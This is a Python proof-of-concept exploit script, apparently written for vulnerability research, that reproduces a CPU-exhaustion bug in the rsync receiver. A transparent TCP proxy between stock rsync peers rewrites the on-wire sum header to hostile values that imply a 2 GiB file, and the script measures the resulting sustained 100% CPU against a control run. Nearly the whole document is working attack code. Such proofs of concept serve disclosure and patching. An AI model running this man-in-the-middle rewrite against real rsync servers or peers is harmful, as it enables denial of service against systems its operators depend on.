#!/usr/bin/env python3
# ---------------------------------------------------------------------------
# R-01 -- pure wire-level reproduction, NO rsync source modification.
#
# The earlier PoCs injected a crafted sum header by patching the sender binary
# (rsync-evil). That proves the receiver bug but requires a modified client.
# This PoC is stronger: BOTH peers are completely stock rsync binaries. A small
# transparent TCP proxy sits between them and rewrites ONLY the 16-byte sum
# header on the wire, exactly as a hostile peer would be able to do.
#
#   stock rsync client  --(proxy : PPORT)-->  stock rsync daemon (: DPORT)
#
# The proxy identifies write_sum_head() output (io.c:2302-2314), four little
# endian int32: count, blength, s2length, remainder, by checking that the
# derived flength matches the basis file. It then substitutes the already
# validated hostile values from research/poc/rsync_r01_bypass.sh:
#   count=16384, blength=131072, remainder=0  ->  flength = 2 GiB
# and forwards it. Everything else is byte-for-byte pass-through.
#
# Two runs are performed: an unmodified control and a patched run. Only the
# patched run should show sustained 100% CPU in the receiver.
#
# Usage: python3 rsync_r01_wire_poc.py --rsync /path/to/stock/rsync
# ---------------------------------------------------------------------------
import argparse
import os
import select
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time

HOST = "127.0.0.1"
SRC_SIZE = 1048576
BASIS_SIZE = 524288
HOSTILE_COUNT = 16384
HOSTILE_BLENGTH = 131072


def log(*a):
    print(*a, flush=True)


def find_sum_header(buf, expected_sizes):
    """Locate the write_sum_head() 16-byte record in a byte stream.

    A candidate must have plausible field values AND a derived flength close
    to the basis/source size. The derived-length check makes accidental
    matches in the file-list / checksum data extremely unlikely.
    """
    cands = []
    for i in range(0, max(0, len(buf) - 15)):
        count, blength, s2length, remainder = struct.unpack_from("<4i", buf, i)
        if not (0 < count < 100000 and 512 <= blength <= 131072
                and 0 <= s2length <= 16 and 0 <= remainder < blength):
            continue
        flength = count * blength
        if remainder:
            flength -= blength - remainder
        dist = min(abs(flength - e) for e in expected_sizes)
        if dist <= max(blength, 4096):
            cands.append((dist, i, (count, blength, s2length, remainder), flength))
    if not cands:
        return None, []
    cands.sort(key=lambda x: (x[0], x[1]))
    best = cands[0]
    return (best[1], best[2], best[3]), cands[:6]


class WireProxy(threading.Thread):
    def __init__(self, listen_port, target_port, patch):
        super().__init__(daemon=True)
        self.listen_port = listen_port
        self.target_port = target_port
        self.patch = patch
        self.srv = socket.socket()
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind((HOST, listen_port))
        self.srv.listen(1)
        self.pending = b""
        self.patched = False
        self.found = None
        self.all_candidates = []
        self.idle_short_flushes = 0
        self.c2s_bytes = 0
        self.s2c_bytes = 0
        self.err = None

    def _c2s(self, data, up):
        self.c2s_bytes += len(data)
        self.pending += data
        if self.patched:
            if self.pending:
                up.sendall(self.pending)
                self.pending = b""
            return
        hit, cands = find_sum_header(self.pending, (BASIS_SIZE, SRC_SIZE))
        if cands and not self.all_candidates:
            self.all_candidates = cands
        if hit:
            off, fields, flength = hit
            orig = self.pending[off:off + 16]
            if self.patch:
                _, _, s2length, _ = fields
                new = struct.pack("<4i", HOSTILE_COUNT, HOSTILE_BLENGTH, s2length, 0)
                self.pending = self.pending[:off] + new + self.pending[off + 16:]
                wire_new = new.hex()
            else:
                wire_new = orig.hex()
            self.found = dict(offset=off, original=orig.hex(), fields=fields,
                              derived_flength=flength, wire_sent=wire_new,
                              rewritten=self.patch)
            self.patched = True
            up.sendall(self.pending)
            self.pending = b""
        elif len(self.pending) > 15:
            # Keep a 15-byte tail so a header split across TCP segments still
            # matches; an idle timeout below flushes it to avoid deadlock.
            up.sendall(self.pending[:-15])
            self.pending = self.pending[-15:]

    def _idle(self, up):
        if not self.pending or self.patched:
            return
        if len(self.pending) > 15:
            up.sendall(self.pending[:-15])
            self.pending = self.pending[-15:]
        else:
            self.idle_short_flushes += 1
            up.sendall(self.pending)
            self.pending = b""

    def run(self):
        try:
            cli, _ = self.srv.accept()
            up = socket.create_connection((HOST, self.target_port), timeout=10)
            with cli, up:
                while True:
                    r, _, _ = select.select([cli, up], [], [], 0.40)
                    if not r:
                        self._idle(up)
                        continue
                    for s in r:
                        data = s.recv(65536)
                        if not data:
                            if self.pending:
                                up.sendall(self.pending)
                                self.pending = b""
                            return
                        if s is cli:
                            self._c2s(data, up)
                        else:
                            self.s2c_bytes += len(data)
                            cli.sendall(data)
        except Exception as e:                       # noqa: BLE001
            self.err = repr(e)
        finally:
            try:
                self.srv.close()
            except OSError:
                pass


def cpu_sampler(stop, samples, t0):
    while not stop.is_set():
        try:
            out = subprocess.check_output(
                ["ps", "-eo", "comm,pcpu,rss", "--no-headers"],
                text=True, stderr=subprocess.DEVNULL)
            cpu, rss = 0.0, 0
            for line in out.splitlines():
                p = line.split()
                if len(p) >= 3 and p[0] == "rsync":
                    try:
                        cpu = max(cpu, float(p[1]))
                        rss = max(rss, int(p[2]))
                    except ValueError:
                        pass
            samples.append((round(time.time() - t0, 1), cpu, rss))
        except Exception:                             # noqa: BLE001
            pass
        stop.wait(0.5)


def write_fixtures(W):
    shutil.rmtree(W, ignore_errors=True)
    os.makedirs(W + "/src", exist_ok=True)
    os.makedirs(W + "/dest", exist_ok=True)
    blob = os.urandom(SRC_SIZE)
    with open(W + "/src/basis.bin", "wb") as f:
        f.write(blob)
    with open(W + "/dest/basis.bin", "wb") as f:
        f.write(blob[:BASIS_SIZE])
    return blob


def run_case(args, patch, dport, pport):
    W = "%s/case_%s" % (args.work, "patched" if patch else "control")
    write_fixtures(W)
    conf = "%s/rsyncd.conf" % W
    with open(conf, "w") as f:
        f.write("pid file = %s/rsyncd.pid\n" % W)
        f.write("port = %d\n" % dport)
        f.write("address = 127.0.0.1\n")
        f.write("use chroot = no\nmax connections = 4\n")
        f.write("log file = %s/rsyncd.log\n" % W)
        f.write("transfer logging = no\n")
        f.write("[test]\n  path = %s/dest\n  read only = no\n" % W)
        f.write("  uid = root\n  gid = root\n")
    os.chmod(conf, 0o644)

    dlog = open(W + "/daemon.out", "wb")
    daemon = subprocess.Popen(
        [args.rsync, "--daemon", "--config=" + conf, "--no-detach"],
        stdout=dlog, stderr=subprocess.STDOUT)
    time.sleep(1.0)
    if daemon.poll() is not None:
        dlog.close()
        return dict(patch=patch, error="DAEMON_EXIT", daemon_out=open(W + "/daemon.out").read()[:400])

    proxy = WireProxy(pport, dport, patch)
    proxy.start()
    time.sleep(0.3)

    samples = []
    stop = threading.Event()
    t0 = time.time()
    samp = threading.Thread(target=cpu_sampler, args=(stop, samples, t0), daemon=True)
    samp.start()

    cmd = [args.rsync, "-a", "--no-W", "--append-verify",
           "--port=%d" % pport, W + "/src/basis.bin",
           "rsync://%s/test/" % HOST]
    rc, out, timed_out = -1, "", False
    try:
        cp = subprocess.run(cmd, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, timeout=35)
        rc, out = cp.returncode, cp.stdout.decode(errors="replace")
    except subprocess.TimeoutExpired as e:
        rc, timed_out = -9, True
        out = (e.stdout or b"").decode(errors="replace")
    elapsed = time.time() - t0
    stop.set()
    samp.join(timeout=2)

    # Tear down everything before the next case.
    subprocess.run(["pkill", "-9", "-x", "rsync"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        daemon.wait(timeout=3)
    except subprocess.TimeoutExpired:
        daemon.kill()
    dlog.close()
    proxy.join(timeout=3)

    peak_cpu = max([s[1] for s in samples] or [0.0])
    peak_rss = max([s[2] for s in samples] or [0])
    sustained = sum(1 for s in samples if s[1] >= 90.0)
    tail = [s for s in samples if s[0] >= max(0, elapsed - 6)]
    with open(W + "/evidence.txt", "w") as f:
        f.write("PATCH=%s\nRC=%s TIMED_OUT=%s ELAPSED=%.2fs\n" % (patch, rc, timed_out, elapsed))
        f.write("PEAK_CPU=%.1f%% PEAK_RSS=%dKB SAMPLES_GE90=%d/%d\n"
                % (peak_cpu, peak_rss, sustained, len(samples)))
        f.write("HEADER=%r\nCANDIDATES=%r\nPROXY_ERR=%r\n"
                % (proxy.found, proxy.all_candidates, proxy.err))
        f.write("IDLE_SHORT_FLUSHES=%d C2S=%d S2C=%d\n"
                % (proxy.idle_short_flushes, proxy.c2s_bytes, proxy.s2c_bytes))
        f.write("CLIENT_OUTPUT:\n%s\n" % out[-1500:])
        f.write("CPU_TIMELINE:\n")
        for s in samples:
            f.write("  t=%s cpu=%s rss=%s\n" % s)
        f.write("TAIL:\n%s\n" % tail)

    return dict(patch=patch, rc=rc, timed_out=timed_out, elapsed=elapsed,
                peak_cpu=peak_cpu, peak_rss=peak_rss,
                sustained=sustained, nsamples=len(samples),
                header=proxy.found, candidates=proxy.all_candidates,
                proxy_err=proxy.err, tail=tail, out=out[-400:], workdir=W)


def main():
    # The stock rsync build here is ASan/UBSan-instrumented. LSan reports a
    # few harmless startup allocations in --version and makes check_output()
    # raise; disable leak reporting for every child process we spawn.
    os.environ["ASAN_OPTIONS"] = (
        "detect_leaks=0:abort_on_error=0:halt_on_error=0:symbolize=0")
    os.environ["UBSAN_OPTIONS"] = "halt_on_error=0:print_stacktrace=0"
    ap = argparse.ArgumentParser()
    ap.add_argument("--rsync", default="/root/vulnresearch/work/rsync-asan/rsync")
    ap.add_argument("--work", default="/tmp/rsync_wire_poc")
    ap.add_argument("--dport-control", type=int, default=18973)
    ap.add_argument("--pport-control", type=int, default=18974)
    ap.add_argument("--dport-patched", type=int, default=18975)
    ap.add_argument("--pport-patched", type=int, default=18976)
    args = ap.parse_args()

    if not os.path.isfile(args.rsync):
        log("RSYNC_BINARY_MISSING", args.rsync)
        return 2
    log("STOCK_BINARY=%s" % args.rsync)
    try:
        ver = subprocess.check_output(
            [args.rsync, "--version"], text=True,
            stderr=subprocess.STDOUT).splitlines()[0]
    except (subprocess.CalledProcessError, OSError) as e:
        ver = "unknown (%s)" % e
    log("VERSION=%s" % ver)
    log("HOSTILE_HEADER count=%d blength=%d remainder=0 -> flength=%d bytes (2 GiB)"
        % (HOSTILE_COUNT, HOSTILE_BLENGTH, HOSTILE_COUNT * HOSTILE_BLENGTH))
    log("")

    ctrl = run_case(args, False, args.dport_control, args.pport_control)
    log("=== CONTROL (bytes untouched) ===")
    log("  RC=%s timed_out=%s elapsed=%.2fs peak_cpu=%.1f%% peak_rss=%dKB high_cpu_samples=%d/%d"
        % (ctrl.get("rc"), ctrl.get("timed_out"), ctrl.get("elapsed", 0),
           ctrl.get("peak_cpu", 0), ctrl.get("peak_rss", 0),
           ctrl.get("sustained", 0), ctrl.get("nsamples", 0)))
    log("  HEADER=%r" % (ctrl.get("header"),))
    if ctrl.get("error"):
        log("  ERROR=%s %s" % (ctrl["error"], ctrl.get("daemon_out", "")))
        return 1

    atk = run_case(args, True, args.dport_patched, args.pport_patched)
    log("")
    log("=== PATCHED ON THE WIRE ===")
    log("  RC=%s timed_out=%s elapsed=%.2fs peak_cpu=%.1f%% peak_rss=%dKB high_cpu_samples=%d/%d"
        % (atk.get("rc"), atk.get("timed_out"), atk.get("elapsed", 0),
           atk.get("peak_cpu", 0), atk.get("peak_rss", 0),
           atk.get("sustained", 0), atk.get("nsamples", 0)))
    log("  HEADER=%r" % (atk.get("header"),))
    log("  PROXY_ERR=%r" % (atk.get("proxy_err"),))
    log("  CPU_TAIL=%r" % (atk.get("tail", [])[-8:],))
    log("")
    log("=== VERDICT ===")
    if not ctrl.get("header") or not atk.get("header"):
        log("  INCONCLUSIVE: sum header was not located in the byte stream")
        return 1
    log("  original sum header : %s" % ctrl["header"]["original"])
    log("  fields              : %r derived_flength=%s"
        % (ctrl["header"]["fields"], ctrl["header"]["derived_flength"]))
    log("  rewritten on wire   : %s" % atk["header"]["wire_sent"])
    if atk.get("sustained", 0) > ctrl.get("sustained", 0) + 2:
        log("  RESULT=REPRODUCED: rewriting only the wire sum header causes sustained CPU exhaustion")
    else:
        log("  RESULT=NOT_REPRODUCED: see evidence.txt for diagnostics")
    log("  EVIDENCE=%s/evidence.txt and %s/evidence.txt"
        % (ctrl.get("workdir"), atk.get("workdir")))
    return 0


if __name__ == "__main__":
    sys.exit(main())
